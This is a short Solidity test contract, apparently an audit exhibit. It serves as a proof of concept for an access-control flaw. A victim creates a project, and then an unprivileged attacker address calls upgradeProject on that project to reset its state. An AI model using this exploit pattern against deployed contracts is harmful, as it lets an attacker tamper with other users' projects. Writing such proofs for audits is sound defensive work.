// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_579_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77AC);
        bytes32 pid = bytes32(uint256(0x1234));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        vm.prank(victim);
        bytes32 req = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
        assertTrue(req != bytes32(0), "victim setup failed");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        // The attacker can also directly reset the victim's project state.
        vm.prank(attacker);
        blueprint.upgradeProject(pid);
    }
}
